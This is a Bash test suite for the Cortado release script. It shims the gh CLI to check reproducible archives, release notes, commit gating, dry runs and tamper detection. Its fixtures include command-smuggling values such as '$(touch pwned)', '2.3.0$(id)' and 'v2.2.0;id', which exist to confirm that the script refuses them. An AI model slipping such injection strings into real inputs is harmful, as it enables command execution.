#!/bin/bash
# ABOUTME: .github/scripts/release.sh and .github/workflows/release.yml: which commit may
# ABOUTME: become a release, a byte-identical archive on every machine, drafts that are safe
# ABOUTME: to retry, and publishing only behind the owner's tag. No network and no GitHub
# ABOUTME: writes: gh is a shim over a state directory. Run with: /bin/bash tests/test_release.sh

umask 077
REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
# shellcheck source=tests/lib/assert.sh
. "$REPO_ROOT/tests/lib/assert.sh" indented
# Mutation runs point these at modified copies.
SCRIPT="${RELEASE_UNDER_TEST:-$REPO_ROOT/.github/scripts/release.sh}"
WORKFLOW="${RELEASE_WORKFLOW_UNDER_TEST:-$REPO_ROOT/.github/workflows/release.yml}"

TEST_BASE=$(mktemp -d) || exit 1
trap 'rm -rf "$TEST_BASE"' EXIT
TEST_BASE=$(cd "$TEST_BASE" && pwd -P) || exit 1

API=repos/gcko/Cortado
BOT='github-actions[bot]'
# The archive of the fixture commit below, on every OS, git version and timezone.
FIXTURE_ZIP_SHA=9cf1adfc7b004e7992dfb129fb07a98f0cafbb98bd6e446b15753243afc66782

digest() {
    local result
    if command -v sha256sum >/dev/null 2>&1; then
        result=$(sha256sum < "$1") || return 1
    else
        result=$(shasum -a 256 < "$1") || return 1
    fi
    printf '%s\n' "${result%% *}"
}

# --- fixture repository: fixed content, names and dates, so fixed commit ids ---------
fixture_git() {
    GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 \
        GIT_AUTHOR_NAME=Fixture GIT_AUTHOR_EMAIL=fixture@example.invalid \
        GIT_COMMITTER_NAME=Fixture GIT_COMMITTER_EMAIL=fixture@example.invalid \
        GIT_AUTHOR_DATE='2026-01-02T03:04:05Z' GIT_COMMITTER_DATE='2026-01-02T03:04:05Z' \
        git -C "$repo" -c commit.gpgsign=false -c core.hooksPath=/dev/null -c core.autocrlf=false "$@"
}

# write_version <version>: VERSION and the literals a release commit moves.
write_version() {
    printf '%s\n' "$1" > "$repo/VERSION"
    printf '%s\n' "badge/Version-$1-green" "## What's New in v$1" "*Cortado v$1 - fixture*" > "$repo/README.md"
    # shellcheck disable=SC2016 # The literal $ver is what the check looks for.
    printf 'assert_eq "version" "%s" "$ver"\n' "$1" > "$repo/tests/test_config_cli.sh"
}

commit_all() {
    fixture_git add -A && fixture_git commit -qm "$1" && head_sha=$(fixture_git rev-parse HEAD)
}

# new_repo <name>: a commit at 2.2.0, then a release commit at 2.3.0.
new_repo() {
    repo="$TEST_BASE/repo-$1"
    mkdir -p "$repo/tests" "$repo/docs/deep dir" || exit 1
    fixture_git init -q --template= --object-format=sha1 -b main || exit 1
    write_version 2.2.0
    printf '%s\n' '# Changelog' '' '## 2.2.0' '' '- Old.' > "$repo/CHANGELOG.md"
    printf '%s\n' '#!/bin/bash' 'echo get' > "$repo/get-cortado.sh"
    printf '%s\n' '#!/bin/bash' 'echo run' > "$repo/run.sh"
    chmod 755 "$repo/run.sh"
    printf '%s\r\n' 'carriage returns stay' > "$repo/docs/crlf.txt"
    printf 'a\000b\377' > "$repo/docs/deep dir/binary file"
    : > "$repo/docs/empty"
    ln -s ../run.sh "$repo/docs/link" || exit 1
    commit_all base || exit 1
    write_version 2.3.0
    # shellcheck disable=SC2016 # Backticks and $( ) must stay literal.
    printf '%s\n' '# Changelog' '' '## 2.3.0' '' 'First line.' '' \
        '- See [install](docs/install.md#x) and `$(touch pwned)`.' '### Fixes' '- "Quoted" \n ${{ x }}' '' \
        '## 2.2.0' '' '- Old.' > "$repo/CHANGELOG.md"
    commit_all release || exit 1
}

# --- shims ----------------------------------------------------------------------------
shim="$TEST_BASE/shim"
mkdir "$shim" || exit 1
# sleep returns at once, counts itself, and makes the tag appear after a set number of calls.
cat > "$shim/sleep" <<'STUB'
#!/bin/bash
printf '%s\n' "$1" >> "$GH_STATE/sleeps"
if [ -f "$GH_STATE/tag_after" ]; then
    left=$(($(cat "$GH_STATE/tag_after") - 1))
    echo "$left" > "$GH_STATE/tag_after"
    if [ "$left" -eq 0 ]; then mv "$GH_STATE/tag_later.json" "$GH_STATE/tag.json"; fi
fi
if [ -x "$GH_STATE/on_sleep" ]; then "$GH_STATE/on_sleep"; fi
exit 0
STUB
cat > "$shim/gh" <<'STUB'
#!/bin/bash
# State: releases.json, assets/<id>, pulls.json, tag.json, bad_attestation, fail (a pattern).
S="$GH_STATE"
printf '%s\n' "$*" >> "$S/calls"
if [ -f "$S/fail" ] && printf '%s\n' "$*" | grep -qE -- "$(cat "$S/fail")"; then
    echo "gh: Server Error (HTTP 502)" >&2
    exit 1
fi
edit() { jq "$@" "$S/releases.json" > "$S/releases.new" && mv "$S/releases.new" "$S/releases.json"; }
missing() { echo '{"message":"Not Found","status":"404"}'; echo "gh: Not Found (HTTP 404)" >&2; exit 1; }
# on_<event> in the state directory changes GitHub's state behind the script's back.
hook() { if [ -x "$S/on_$1" ]; then "$S/on_$1"; fi; }
next_id() { local n; n=$(($(cat "$S/ids") + 1)); echo "$n" > "$S/ids"; echo "$n"; }
kind="$1 ${2:-}"
case "$kind" in
    "release upload")
        printf 'UPLOAD %s\n' "$3" >> "$S/writes"
        tag="$3"; shift 3
        clobber=0
        while [ "$#" -gt 0 ]; do
            case "$1" in
                --clobber) clobber=1 ;;
                --repo) shift ;;
                *)
                    name=$(basename "$1"); id=$(next_id)
                    if [ "$clobber" -eq 0 ] && jq -e --arg t "$tag" --arg n "$name" \
                        'any(.[]; .tag_name == $t and any(.assets[]; .name == $n))' "$S/releases.json" >/dev/null; then exit 1; fi
                    cp "$1" "$S/assets/$id"
                    if [ "$(cat "$S/corrupt_upload" 2>/dev/null)" = "$name" ]; then echo x >> "$S/assets/$id"; fi
                    edit --arg t "$tag" --arg n "$name" --argjson id "$id" \
                        'map(if .tag_name == $t then .assets = ([.assets[] | select(.name != $n)] + [{id:$id,name:$n}]) else . end)'
                    ;;
            esac
            shift
        done
        hook upload
        exit 0
        ;;
    "attestation verify")
        if [ "$(cat "$S/bad_attestation" 2>/dev/null)" = "$(basename "$3")" ]; then echo "no attestations found" >&2; exit 1; fi
        exit 0
        ;;
    api*) shift ;;
    *) echo "gh shim: unexpected $*" >&2; exit 64 ;;
esac
method=GET input="" path="" pages=1
while [ "$#" -gt 0 ]; do
    case "$1" in
        --method) method="$2"; shift ;;
        --input) input="$2"; shift ;;
        -H) shift ;;
        --paginate) pages=all ;;
        *) path="$1" ;;
    esac
    shift
done
[ "$method" = GET ] || printf '%s %s\n' "$method" "$path" >> "$S/writes"
[ -z "$input" ] || cp "$input" "$S/last_body"
path="${path#repos/gcko/Cortado/}"
case "$method $path" in
    "GET commits/"*/pulls)
        left=$(cat "$S/pulls_empty" 2>/dev/null || echo 0)
        if [ "$left" -gt 0 ]; then echo $((left - 1)) > "$S/pulls_empty"; echo '[]'; else cat "$S/pulls.json"; fi
        ;;
    # Two pages, printed one after the other, as gh --paginate can. Without it, only the first.
    "GET releases?per_page=100")
        if [ "$pages" != all ]; then jq -c '.[:1]' "$S/releases.json"; elif [ -f "$S/hide_drafts" ]; then jq -c 'map(select(.draft == false))' "$S/releases.json"; else jq -c '.[:1], .[1:]' "$S/releases.json"; fi ;;
    "GET releases/latest")
        if [ -f "$S/latest_stays" ]; then jq '.[0]' "$S/releases.json"; exit 0; fi
        jq -e '[.[] | select(.draft == false and .prerelease == false)] | (map(select(.latest)) + reverse)[0] // empty' "$S/releases.json" || missing ;;
    "POST releases")
        jq -e --arg a "${CREATE_AUTHOR:-github-actions[bot]}" --argjson id "$(next_id)" \
            '. + {id:$id,author:{login:$a},assets:[]}' "$input" > "$S/new.json"
        edit --slurpfile n "$S/new.json" '. + $n'
        cat "$S/new.json"
        ;;
    "GET releases/assets/"*) [ -f "$S/assets/${path##*/}" ] || missing; cat "$S/assets/${path##*/}" ;;
    "GET releases/"*) jq -e --argjson id "${path##*/}" '.[] | select(.id == $id)' "$S/releases.json" || missing ;;
    "PATCH releases/"*)
        if [ -f "$S/ignore_patch" ]; then jq --argjson id "${path##*/}" '.[] | select(.id == $id)' "$S/releases.json"; exit 0; fi
        # The answer shows the release as this request left it, before anyone else's change.
        edit --argjson id "${path##*/}" --slurpfile b "$input" \
            'map(if $b[0].make_latest == "true" then .latest = false else . end)
             | map(if .id == $id then . + $b[0] + {latest: ($b[0].make_latest == "true")} else . end)'
        jq --argjson id "${path##*/}" '.[] | select(.id == $id)' "$S/releases.json"
        hook patch
        ;;
    "DELETE releases/"*) edit --argjson id "${path##*/}" 'map(select(.id != $id))' ;;
    "GET git/ref/tags/"*) [ -f "$S/tag.json" ] || missing; cat "$S/tag.json" ;;
    *) echo "gh shim: unexpected $method $path" >&2; exit 64 ;;
esac
STUB
chmod +x "$shim/gh" "$shim/sleep"

# --- one GitHub per case ------------------------------------------------------------------
pull_json() {
    # pull_json [jq edit]: the merged release pull request, as commits/<sha>/pulls lists it.
    jq -cn --arg sha "$head_sha" '[{merged_at:"2026-01-02T03:04:05Z", merge_commit_sha:$sha,
        base:{ref:"main",repo:{full_name:"gcko/Cortado"}},
        head:{ref:"release/v2.3.0",repo:{full_name:"gcko/Cortado"}}}]' | jq -c "${1:-.}"
}
tag_json() {
    jq -cn --arg sha "${1:-$head_sha}" --arg type "${2:-commit}" '{ref:"refs/tags/v2.3.0",object:{sha:$sha,type:$type}}'
}
# github: a fresh state where v2.2.0 is the latest release.
github() {
    state=$(mktemp -d "$TEST_BASE/state.XXXXXX") || exit 1
    mkdir "$state/assets" "$state/tmp"
    echo 100 > "$state/ids"
    : > "$state/calls"
    : > "$state/writes"
    : > "$state/output"
    pull_json > "$state/pulls.json"
    echo '[{"id":1,"tag_name":"v2.2.0","draft":false,"prerelease":false,"author":{"login":"gcko"},"target_commitish":"x","assets":[]}]' \
        > "$state/releases.json"
}

# release <args...>: run the script as a job would. Knobs: EVENT, REF, SHA, SLUG, RUN_ID, TAG, SUMS, CONFIG, ZONE.
release() {
    out=$(cd "$repo" && PATH="$shim:$PATH" GH_STATE="$state" GH_TOKEN=fixture HOME="$state" \
        GITHUB_EVENT_NAME="${EVENT-push}" GITHUB_REF="${REF-refs/heads/main}" GITHUB_SHA="${SHA-$head_sha}" \
        GITHUB_REPOSITORY="${SLUG-gcko/Cortado}" GITHUB_RUN_ID="${RUN_ID-777}" GITHUB_OUTPUT="$state/output" \
        TAG="${TAG-v2.3.0}" SUMS="${SUMS-$sums}" TMPDIR="$state/tmp" RUNNER_TEMP="$state/tmp" \
        GIT_CONFIG_GLOBAL="${CONFIG:-/dev/null}" GIT_CONFIG_NOSYSTEM=1 TZ="${ZONE:-UTC}" \
        /bin/bash "$SCRIPT" "$@" 2>&1 < /dev/null)
    status=$?
}
writes() { cat "$state/writes"; }
assert_ok() {
    assert_eq "$1: succeeds" 0 "$status"
    [ "$status" -eq 0 ] || printf '    %s\n' "$out"
}
# assert_refused <desc> <message>: fails, says why, and wrote nothing to GitHub.
assert_refused() {
    assert_eq "$1: fails" 1 "$status"
    assert_contains "$1: says why" "$2" "$out"
    assert_empty "$1: writes nothing to GitHub" "$(writes)"
}
sums=""

echo "=== release.sh build ==="
assert_rc 'release.sh is valid Bash 3.2' 0 /bin/bash -n "$SCRIPT"

new_repo main
good_repo="$repo" good_sha="$head_sha"
github
dist="$TEST_BASE/dist"
release build HEAD Cortado-2.3.0 "$dist"
assert_ok 'build'
assert_eq 'the archive of a fixed commit is the same bytes on every machine' "$FIXTURE_ZIP_SHA" "$(digest "$dist/Cortado-source.zip")"
assert_eq 'build writes exactly the three assets' "Cortado-source.zip SHA256SUMS get-cortado.sh" "$(cd "$dist" && LC_ALL=C ls -A | tr '\n' ' ' | sed 's/ $//')"
assert_eq 'SHA256SUMS lists the zip, then get-cortado.sh' \
    "$(digest "$dist/Cortado-source.zip")  Cortado-source.zip
$(digest "$dist/get-cortado.sh")  get-cortado.sh" "$(cat "$dist/SHA256SUMS")"
assert_rc 'get-cortado.sh is the one in the commit' 0 cmp -s "$repo/get-cortado.sh" "$dist/get-cortado.sh"
sums=$(digest "$dist/SHA256SUMS")

unpacked="$TEST_BASE/unpacked"
mkdir "$unpacked"
unzip -q "$dist/Cortado-source.zip" -d "$unpacked"
assert_rc 'the archive holds the committed bytes, line endings included' 0 cmp -s "$repo/docs/crlf.txt" "$unpacked/Cortado-2.3.0/docs/crlf.txt"
assert_rc 'the archive keeps binary files' 0 cmp -s "$repo/docs/deep dir/binary file" "$unpacked/Cortado-2.3.0/docs/deep dir/binary file"
assert_eq 'the archive keeps executable bits' yes "$([ -x "$unpacked/Cortado-2.3.0/run.sh" ] && echo yes || echo no)"
assert_eq 'the archive keeps symbolic links' ../run.sh "$(readlink "$unpacked/Cortado-2.3.0/docs/link")"

printf '%s\n' '[core]' '	autocrlf = true' "	attributesFile = $TEST_BASE/hostile-attributes" '[tar]' '	umask = 0077' > "$TEST_BASE/hostile-config"
printf '%s\n' 'docs/** export-ignore' '* text eol=crlf' > "$TEST_BASE/hostile-attributes"
CONFIG="$TEST_BASE/hostile-config" ZONE=Asia/Kathmandu release build "$head_sha" Cortado-2.3.0 "$TEST_BASE/dist-tz"
assert_ok 'build in another timezone with a hostile git config'
assert_rc 'timezone and git config do not change the archive' 0 cmp -s "$dist/Cortado-source.zip" "$TEST_BASE/dist-tz/Cortado-source.zip"
printf 'dirty\n' > "$repo/run.sh.extra"
(cd "$repo/docs" && PATH="$shim:$PATH" GH_STATE="$state" /bin/bash "$SCRIPT" build HEAD Cortado-2.3.0 "$TEST_BASE/dist-sub") >/dev/null 2>&1
assert_rc 'a subdirectory and an untracked file do not change the archive' 0 cmp -s "$dist/Cortado-source.zip" "$TEST_BASE/dist-sub/Cortado-source.zip"
rm "$repo/run.sh.extra"

release build HEAD Cortado-2.3.0 "$dist"
assert_refused 'build into a directory that holds files' "is not empty"
for bad in Cortado-9.9.9 Cortado-2.3.0/ ../Cortado-2.3.0 ''; do
    release build HEAD "$bad" "$TEST_BASE/dist-bad"
    assert_refused "archive prefix [$bad]" "archive prefix"
done
release build no-such-commit Cortado-2.3.0 "$TEST_BASE/dist-bad"
assert_refused 'an unknown commit' "Not a commit"

new_repo ignore
printf '%s\n' 'docs/empty export-ignore' > "$repo/.gitattributes"
commit_all ignore || exit 1
release build HEAD Cortado-2.3.0 "$TEST_BASE/dist-ignore"
assert_refused 'an export-ignore that drops a file from the archive' "differ from the commit"
repo="$good_repo" head_sha="$good_sha"

echo "=== release.sh notes ==="
github
release notes 2.3.0
assert_ok 'notes'
note=$out
assert_contains 'notes hold the CHANGELOG section, blank lines between paragraphs included' "First line.

- See" "$out"
assert_eq 'notes start with the section text' "First line." "$(printf '%s\n' "$out" | head -n 1)"
assert_not_contains 'notes hold no doubled blank lines' "


" "$out"
assert_not_contains 'notes stop at the next release' "Old." "$out"
assert_contains 'notes keep subheadings' "### Fixes" "$out"
# shellcheck disable=SC2016
assert_contains 'notes keep backticks and $( ) as text' '`$(touch pwned)`' "$out"
assert_contains 'notes point docs links at the tag' '](https://github.com/gcko/Cortado/blob/v2.3.0/docs/install.md#x)' "$out"
assert_contains 'notes say how to upgrade' 'cortado update' "$out"
assert_contains 'notes say how to check provenance' 'gh attestation verify Cortado-source.zip --repo gcko/Cortado' "$out"
# --signer-workflow alone accepts a signature made by the workflow on any branch.
unpinned=$( (printf '%s\n' "$out"; cd "$REPO_ROOT" && cat README.md docs/*.md .claude/skills/cortado-release/SKILL.md) |
    awk '/\\$/ { sub(/\\$/, ""); joined = joined $0; next } { print joined $0; joined = "" }' |
    grep 'gh attestation verify .*--repo' | grep -vE -- '--signer-workflow gcko/Cortado/.github/workflows/release.yml.* --source-ref refs/heads/main( |$)')
assert_empty 'every verify command we print or document accepts only a signature made on main' "$unpinned"
release notes 2.4.0
assert_refused 'no CHANGELOG section' "CHANGELOG.md has no"
release notes '2.3.0 '
assert_refused 'notes for something that is not a version' "Not a version"
new_repo notes
printf '%s\n' '## 2.3.0' '' '## 2.2.0' '- Old.' > "$repo/CHANGELOG.md"
commit_all empty || exit 1
release notes 2.3.0
assert_refused 'an empty CHANGELOG section' "is empty"
printf '%s\n' '## 2.3.0' '- A' '## 2.3.0' '- B' > "$repo/CHANGELOG.md"
commit_all twice || exit 1
release notes 2.3.0
assert_refused 'a repeated CHANGELOG section' "more than once"
printf '%s\n' '## 2x3x0' '- A' > "$repo/CHANGELOG.md"
commit_all dots || exit 1
release notes 2.3.0
assert_refused 'a heading that only matches as a pattern' "CHANGELOG.md has no"
repo="$good_repo" head_sha="$good_sha"

echo "=== release.sh ci-build: which commit may become a release ==="
n=0
ci_build() { n=$((n + 1)); release ci-build "$TEST_BASE/ci-$n"; }
github
ci_build
assert_ok 'a merged release pull request'
assert_eq 'ci-build hands on the tag and the SHA256SUMS digest' "tag=v2.3.0
sums=$sums" "$(cat "$state/output")"
assert_rc 'ci-build makes the release archive' 0 cmp -s "$dist/Cortado-source.zip" "$TEST_BASE/ci-$n/Cortado-source.zip"
assert_empty 'ci-build writes nothing to GitHub' "$(writes)"

refuse_build() {
    ci_build
    assert_refused "$1" "$2"
    assert_empty "$1: hands on no outputs" "$(cat "$state/output")"
    assert_eq "$1: builds nothing" absent "$([ -e "$TEST_BASE/ci-$n/Cortado-source.zip" ] && echo present || echo absent)"
}
for event in pull_request pull_request_target schedule ''; do
    github; EVENT="$event" refuse_build "event [$event]" "never makes a release"
done
github; SLUG=someone/Cortado refuse_build 'a fork' "Not gcko/Cortado"
github; REF=refs/heads/release/v2.3.0 refuse_build 'a push to an unmerged branch' "refs/heads/main"
github; REF=refs/heads/mainline refuse_build 'a branch whose name starts with main' "refs/heads/main"
github; SHA=0000000000000000000000000000000000000000 refuse_build 'a checkout of another commit' "is not the commit"
for sha in main '' "$(printf '%s' "$head_sha" | cut -c1-12)"; do
    github; SHA="$sha" refuse_build "GITHUB_SHA [$sha]" "not a full commit"
done

bad_pull() {
    github
    pull_json "$2" > "$state/pulls.json"
    refuse_build "$1" "not the merge of release/v2.3.0"
}
bad_pull 'a pull request from a fork' '.[0].head.repo.full_name = "someone/Cortado"'
bad_pull 'a pull request whose fork is gone' '.[0].head.repo = null'
bad_pull 'a pull request that never merged' '.[0].merged_at = null'
bad_pull 'another merge that touches VERSION' '.[0].head.ref = "feat/bump"'
bad_pull 'a release branch for another version' '.[0].head.ref = "release/v2.4.0"'
bad_pull 'a release branch with a suffix' '.[0].head.ref = "release/v2.3.0-x"'
bad_pull 'a pull request merged as another commit' '.[0].merge_commit_sha = "abc"'
bad_pull 'a pull request into another branch' '.[0].base.ref = "develop"'
bad_pull 'a pull request in another repository' '.[0].base.repo.full_name = "someone/Cortado"'
bad_pull 'two pull requests for one commit' '. + .'
bad_pull 'a response that is not a list' '.[0]'
github; echo '[]' > "$state/pulls.json"
refuse_build 'a direct push with no pull request' "not the merge of release/v2.3.0"
github; echo 3 > "$state/pulls_empty"
ci_build
assert_ok 'a pull request GitHub lists only after a few seconds'
github; echo 'commits/' > "$state/fail"
refuse_build 'a failed pull request lookup' "not the merge of release/v2.3.0"

latest_release() { jq -c --arg t "$1" '.[0].tag_name = $t' "$state/releases.json" > "$state/r" && mv "$state/r" "$state/releases.json"; }
github; latest_release v2.10.0
refuse_build 'a version older than the latest release' "is not newer than"
github; latest_release v2.3.0
ci_build
assert_ok 'a rebuild of the latest release (a re-run)'
github; latest_release 2.3.0
refuse_build 'a latest release tagged without its v' "Unexpected latest release"
github; latest_release 'v2.2.0;id'
refuse_build 'a latest release with a strange tag' "Unexpected latest release"
github; echo 'releases/latest' > "$state/fail"
refuse_build 'a failed latest release lookup' "Could not read the latest release"

# VERSION itself, each in a commit of its own.
new_repo version
bad_version() {
    printf "$2" > "$repo/VERSION"
    commit_all "$1" || exit 1
    github
    refuse_build "VERSION $1" "VERSION must be one"
}
bad_version 'with a v' 'v2.3.0\n'
bad_version 'with a leading zero' '2.03.0\n'
bad_version 'with two lines' '2.3.0\n2.4.0\n'
bad_version 'with a blank second line' '2.3.0\n\n'
bad_version 'without a newline' '2.3.0'
bad_version 'with a suffix' '2.3.0-rc1\n'
bad_version 'with two parts' '2.3\n'
bad_version 'with a carriage return' '2.3.0\r\n'
# shellcheck disable=SC2016 # Shell text must stay text.
bad_version 'with shell text' '2.3.0$(id)\n'
bad_version 'with a number too long to compare' '2.3.99999999999999999999\n'
bad_version 'empty' ''
write_version 2.3.0
commit_all good || exit 1
printf 'x\n' >> "$repo/run.sh"
commit_all unrelated || exit 1
github
refuse_build 'a commit that does not change VERSION' "does not change VERSION"

# Without the parent commit there is nothing to compare VERSION with.
new_repo shallow
fixture_git checkout -q --orphan alone && commit_all alone || exit 1
github
refuse_build 'a commit whose parent cannot be read' "Could not read VERSION before this commit"

new_repo literals
literal() {
    write_version 2.3.0
    printf '%s\n' "$3" > "$repo/$2"
    commit_all "literal $1" || exit 1
    # The parent must hold another version for a push, so build as a dry run.
    github
    EVENT=workflow_dispatch refuse_build "a stale $1" "do not all say 2.3.0"
}
literal 'README badge' README.md "badge/Version-2.2.0-green
## What's New in v2.3.0
*Cortado v2.3.0 - fixture*"
literal "README What's New" README.md "badge/Version-2.3.0-green
## What's New in v2.2.0
*Cortado v2.3.0 - fixture*"
literal 'README footer' README.md "badge/Version-2.3.0-green
## What's New in v2.3.0
*Cortado v2.2.0 - fixture*"
# shellcheck disable=SC2016
literal 'version test' tests/test_config_cli.sh 'assert_eq "version" "2.2.0" "$ver"'
repo="$good_repo" head_sha="$good_sha"

echo "=== release.sh dry run ==="
dry_tag=v0.0.0-dryrun.777
github; latest_release v2.3.0
EVENT=workflow_dispatch ci_build
assert_ok 'a dry run builds a version that is already released'
assert_contains 'a dry run uses a tag no release has' "tag=$dry_tag" "$(cat "$state/output")"
assert_empty 'a dry run archive unpacks nowhere a release does' "$(unzip -Z1 "$TEST_BASE/ci-$n/Cortado-source.zip" | grep -v '^Cortado-2.3.0-dryrun/')"
assert_not_contains 'a dry run asks for no pull request' "/pulls" "$(cat "$state/calls")"
dry_dist="$TEST_BASE/ci-$n"
dry_sums=$(digest "$dry_dist/SHA256SUMS")
github; EVENT=workflow_dispatch RUN_ID='7;id' refuse_build 'a strange run id' "GITHUB_RUN_ID"
github; EVENT=workflow_dispatch REF=refs/heads/feat/x ci_build
assert_ok 'a dispatch from a branch may build'
github; EVENT=workflow_dispatch REF=refs/heads/feat/x TAG=$dry_tag SUMS=$dry_sums release draft "$dry_dist"
assert_refused 'a dispatch from a branch drafts nothing' "refs/heads/main"
github; EVENT=workflow_dispatch TAG=v2.3.0 release draft "$dist"
assert_refused 'a dry run cannot draft a real version' "does not match"

github
EVENT=workflow_dispatch TAG=$dry_tag SUMS=$dry_sums release draft "$dry_dist"
assert_ok 'a dry run drafts, uploads and verifies'
assert_eq 'a dry run leaves a draft until it is discarded' true "$(jq '.[1].draft' "$state/releases.json")"
EVENT=workflow_dispatch TAG=$dry_tag SUMS=$dry_sums release publish
assert_eq 'a dry run cannot publish' 1 "$status"
assert_contains 'a dry run cannot publish: says why' "A dry run is never published" "$out"
assert_eq 'a dry run cannot publish: the draft stays a draft' true "$(jq '.[1].draft' "$state/releases.json")"
EVENT=workflow_dispatch TAG=$dry_tag release discard-dry-run
assert_ok 'discard-dry-run'
assert_eq 'discard-dry-run deletes only its own draft' v2.2.0 "$(jq -r '.[].tag_name' "$state/releases.json")"
EVENT=workflow_dispatch TAG=$dry_tag release discard-dry-run
assert_ok 'discard-dry-run with nothing to discard'

# hook <event> <jq edit or shell line>: change GitHub's state when the script next does that.
# The jq edit gets our release; a line starting with ! is run as shell, in the state directory.
# shellcheck disable=SC2016 # The hook expands its own variables.
hook() {
    case "$2" in
        '!'*) printf '%s\n' '#!/bin/bash' 'cd "$GH_STATE" || exit 1' "${2#!}" ;;
        *) printf '%s\n' '#!/bin/bash' 'cd "$GH_STATE" || exit 1' \
            "jq 'map(if .id == 9 then ($2) else . end)' releases.json > hooked && mv hooked releases.json" ;;
    esac > "$state/on_$1"
    chmod +x "$state/on_$1"
}
# seed <tag> <jq edit>: one release with our three assets, then the edit.
seed() {
    local name id=10 assets='[]'
    for name in Cortado-source.zip get-cortado.sh SHA256SUMS; do
        id=$((id + 1))
        cp "$dist/$name" "$state/assets/$id"
        assets=$(jq -cn --argjson a "$assets" --arg n "$name" --argjson id "$id" '$a + [{id:$id,name:$n}]')
    done
    jq -c --argjson a "$assets" --arg t "$1" --arg s "$head_sha" --arg bot "$BOT" --arg note "$note" '. + [({id:9,tag_name:$t,draft:true,
        prerelease:false,author:{login:$bot},target_commitish:$s,name:"Cortado v2.3.0",body:$note,assets:$a} | '"${2:-.}"')]' \
        "$state/releases.json" > "$state/r" && mv "$state/r" "$state/releases.json"
}
github; seed "$dry_tag" '.draft = false'
EVENT=workflow_dispatch TAG=$dry_tag release discard-dry-run
assert_refused 'discarding a published release' "Not deleting"
github; seed "$dry_tag" '.author.login = "gcko"'
EVENT=workflow_dispatch TAG=$dry_tag release discard-dry-run
assert_refused "discarding someone else's draft" "Not deleting"
github; seed "$dry_tag"; seed "$dry_tag"
EVENT=workflow_dispatch TAG=$dry_tag release discard-dry-run
assert_refused 'discarding when two drafts have the tag' "Not deleting any"
github; seed "$dry_tag"; echo 'method DELETE' > "$state/fail"
EVENT=workflow_dispatch TAG=$dry_tag release discard-dry-run
assert_refused 'a draft GitHub refuses to delete' "Could not delete"
github; seed v2.3.0
EVENT=workflow_dispatch TAG=v2.3.0 release discard-dry-run
assert_refused 'discarding a real release draft' "does not match"
github; seed v2.3.0
release discard-dry-run
assert_refused 'discarding from a release run' "Only a dry run"

echo "=== release.sh draft ==="
github
release draft "$dist"
assert_ok 'the first draft'
assert_eq 'the first draft: one create, one upload' "POST $API/releases
UPLOAD v2.3.0" "$(writes)"
assert_eq 'the draft is a draft for the merge commit' "true false v2.3.0 $head_sha Cortado v2.3.0" \
    "$(jq -r '.[1] | "\(.draft) \(.prerelease) \(.tag_name) \(.target_commitish) \(.name)"' "$state/releases.json")"
# shellcheck disable=SC2016
assert_contains 'the notes arrive as text' '- "Quoted" \n ${{ x }}' "$(jq -r '.[1].body' "$state/releases.json")"
assert_eq 'the draft holds the three assets' "Cortado-source.zip SHA256SUMS get-cortado.sh" \
    "$(jq -r '[.[1].assets[].name] | sort | join(" ")' "$state/releases.json")"
for name in Cortado-source.zip SHA256SUMS get-cortado.sh; do
    call=$(grep "^attestation verify .*/$name " "$state/calls")
    for flag in '--repo gcko/Cortado' '--signer-workflow gcko/Cortado/.github/workflows/release.yml' \
        "--source-digest $head_sha" '--source-ref refs/heads/main' '--deny-self-hosted-runners'; do
        assert_contains "the $name attestation is checked with $flag" "$flag" "$call"
    done
done
: > "$state/writes"
release draft "$dist"
assert_ok 'a second run'
assert_eq 'a second run reuses the draft' "PATCH $API/releases/101
UPLOAD v2.3.0" "$(writes)"
assert_eq 'a second run leaves one draft with three assets' "2 3" "$(jq -r '"\(length) \(.[1].assets | length)"' "$state/releases.json")"

github; seed v2.3.0 '.draft = false | .author.login = "gcko"'
release draft "$dist"
assert_ok 'an identical published release'
assert_empty 'an identical published release: writes nothing' "$(writes)"
github; seed v2.3.0 '.draft = false'; echo x >> "$state/assets/11"
release draft "$dist"
assert_refused 'a published release with another zip' "SHA256SUMS does not match"
github; seed v2.3.0 '.draft = false | .assets = .assets[:2]'
release draft "$dist"
assert_refused 'a published release with an asset missing' "exactly"
github; seed v2.3.0 '.draft = false | .assets += [{id:99,name:"extra"}]'
release draft "$dist"
assert_refused 'a published release with an extra asset' "exactly"
github; seed v2.3.0; seed v2.3.0
release draft "$dist"
assert_refused 'two releases for the tag' "2 releases"
for edit in '.author.login = "gcko"' '.target_commitish = "main"' '.prerelease = true' '.assets += [{id:99,name:"extra"}]'; do
    github; seed v2.3.0 "$edit"
    release draft "$dist"
    assert_refused "a draft with $edit" "not this workflow's draft"
done
github; echo 'per_page' > "$state/fail"
release draft "$dist"
assert_refused 'a failed release list' "Could not list"

github; SUMS='' release draft "$dist"
assert_refused 'a run without the build digest' "SUMS is not a SHA-256 digest"
github; SUMS=$(printf '%064d' 0) release draft "$dist"
assert_refused 'an artifact swapped between jobs' "not the one the build job made"
tampered="$TEST_BASE/tampered"
cp -R "$dist" "$tampered"; echo x >> "$tampered/get-cortado.sh"
github; release draft "$tampered"
assert_refused 'a file swapped between jobs' "SHA256SUMS does not match"
cp "$dist/get-cortado.sh" "$tampered/get-cortado.sh"; echo x > "$tampered/.extra"
github; release draft "$tampered"
assert_refused 'an extra file between jobs' "exactly"
rm "$tampered/.extra" "$tampered/get-cortado.sh"; ln -s "$dist/get-cortado.sh" "$tampered/get-cortado.sh"
github; release draft "$tampered"
assert_refused 'a symbolic link between jobs' "exactly"
github; REF=refs/heads/x release draft "$dist"
assert_refused 'drafting from a branch' "refs/heads/main"
github; EVENT=pull_request release draft "$dist"
assert_refused 'drafting from a pull request' "never makes a release"
github; SLUG=someone/Cortado release draft "$dist"
assert_refused 'drafting from a fork' "Not gcko/Cortado"
github; TAG=v2.4.0 release draft "$dist"
assert_refused 'drafting another version' "does not match"

github; hook upload '!jq ". + [.[1] + {id:10}]" releases.json > hooked && mv hooked releases.json'
release draft "$dist"
assert_eq 'a second release that appears during the upload: fails' 1 "$status"
assert_contains 'a second release that appears during the upload: says why' "2 releases" "$out"
github; hook upload '!jq ".[1].author.login = \"gcko\"" releases.json > hooked && mv hooked releases.json'
release draft "$dist"
assert_eq 'a draft replaced during the upload: fails' 1 "$status"
assert_contains 'a draft replaced during the upload: says why' "not this workflow's draft" "$out"
github; echo get-cortado.sh > "$state/corrupt_upload"
release draft "$dist"
assert_eq 'a damaged upload: fails' 1 "$status"
